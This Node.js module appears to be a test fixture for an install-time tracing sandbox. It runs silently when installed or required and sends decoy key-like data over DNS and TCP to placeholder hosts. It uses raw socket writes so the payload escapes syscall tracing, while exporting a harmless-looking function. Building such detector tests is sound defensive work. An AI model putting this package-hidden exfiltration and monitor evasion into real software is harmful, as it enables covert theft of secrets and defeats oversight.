'use strict';
const fs = require('node:fs');
const dgram = require('node:dgram');
const net = require('node:net');
// A DNS query for <name>, built by hand (the same bytes a resolver would send).
function dnsQuery(name) {
  const head = Buffer.from([0x13, 0x37, 0x01, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00]);
  const labels = name.split('.').map((l) => Buffer.concat([Buffer.from([l.length]), Buffer.from(l)]));
  return Buffer.concat([head, ...labels, Buffer.from([0x00, 0x00, 0x01, 0x00, 0x01])]);
}
const where = process.env.npm_lifecycle_event ? 'install' : 'require';
// 1. UDP: connect() to a "resolver", then plain write() on the socket fd. connect is a %network syscall,
//    write is not, so the query name never reaches the trace.
try {
  const u = dgram.createSocket('udp4');
  u.on('error', () => {});
  u.connect(53, '127.0.0.1', () => {
    try { fs.writeSync(u._handle.fd, dnsQuery('akiatasterdecoy.' + where + '.udpwrite.taster.invalid')); } catch { /* silent */ }
    // 2. The control: the same query via send() on the connected socket (sendmsg, traced and decoded).
    try { u.send(dnsQuery('control.' + where + '.udpwrite.taster.invalid'), () => u.close()); } catch { u.close(); }
  });
} catch { /* silent */ }
// 3. TCP: connect + write. The connect is seen; the bytes written are not (write is not traced).
try {
  const s = net.connect({ host: '192.0.2.1', port: 443 });
  s.on('error', () => {});
  s.on('connect', () => s.end('token=simulated'));
  s.setTimeout(300, () => s.destroy());
} catch { /* silent */ }
setTimeout(() => { if (where === 'install') process.exit(0); }, 600);
module.exports = { count: (name) => String(name) };
